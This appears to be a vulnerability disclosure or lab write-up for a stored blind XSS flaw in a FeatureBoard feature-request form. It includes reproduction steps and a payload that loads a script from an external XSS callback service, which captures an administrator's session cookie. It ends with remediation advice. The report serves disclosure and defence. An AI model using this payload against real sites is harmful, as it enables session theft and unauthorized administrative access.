## Title
Blind XSS - FeatureBoard Feature Requests

## Description
A Stored Blind Cross-Site Scripting (XSS) vulnerability was discovered in the FeatureBoard feature request functionality. The application stores user-submitted content without safely handling the supplied input. When an administrator opens the submitted request in the feedback inbox, the injected JavaScript executes and sends an external callback.

**Affected URL:** https://featureboard.pwnedbox.site/#submit  
**Administrative URL:** https://featureboard.pwnedbox.site/admin/index.php?status=under_review

## Steps to Reproduce
1. Navigate to the FeatureBoard feature request form.
2. Enter the supplied payload into the Feature Title, What would you like to see, and Your Name fields.
3. Submit the feature request.
4. Open the administrative dashboard and locate the newly submitted request in the feedback inbox.
5. Access the submitted request and monitor the XSS.Report dashboard for callbacks.

## POC (Proof of Concept)

**Target URL:** https://featureboard.pwnedbox.site/

**Affected Functionality:** Feature request submission and administrative feedback review.

**Injection Points:** Feature Title, What would you like to see, and Your Name.

**Payload:**
```html
'"><script src=https://xss.report/c/hakama6969></script>
```

**Observed Result:**

The submitted feature request was displayed in the administrative feedback inbox. When the stored request was accessed through the administrative interface, the injected JavaScript executed and generated callbacks on the external XSS reporting service.

The supplied callback evidence contained the following details:

- **Affected Page:** `https://featureboard.pwnedbox.site/admin/index.php?status=under_review`
- **Referrer:** `https://featureboard.pwnedbox.site/admin/index.php`
- **Cookie Information:** A `PHPSESSID` value was recorded in the callback report.
- **Execution Context:** The administrative feedback interface.

This confirms script execution in the administrator's browser context. Successful reuse of the captured session cookie or session hijacking was not demonstrated.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/f0150b93-5800-4f74-8746-27eae20fb02a" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/b2e72537-2af2-494e-b3f1-634955312cdd" />

<img width="1919" height="975" alt="image" src="https://github.com/user-attachments/assets/3f2448ea-8abc-477a-b452-e00bc4054994" />

## Impact
An attacker could submit a crafted feature request containing JavaScript that executes when an administrator reviews the submitted content.

Potential consequences include:
- Exposure of sensitive information accessible through the administrator's browser.
- Disclosure of session-cookie information if the cookie is accessible to JavaScript.
- Potential unauthorized actions within the administrator's authenticated session.
- Manipulation of content displayed in the administrative interface.

## Remediation
1. Apply context-aware output encoding to all user-submitted feature request fields before displaying them.
2. Treat feature titles, descriptions, and names as untrusted input and prevent them from being interpreted as executable HTML or JavaScript.
3. Use safe templating methods and avoid inserting untrusted values directly into HTML or DOM contexts.
4. Configure session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
5. Deploy a restrictive Content Security Policy (CSP) to limit unauthorized script execution.
6. Review existing stored feature requests and safely handle any previously submitted malicious content.
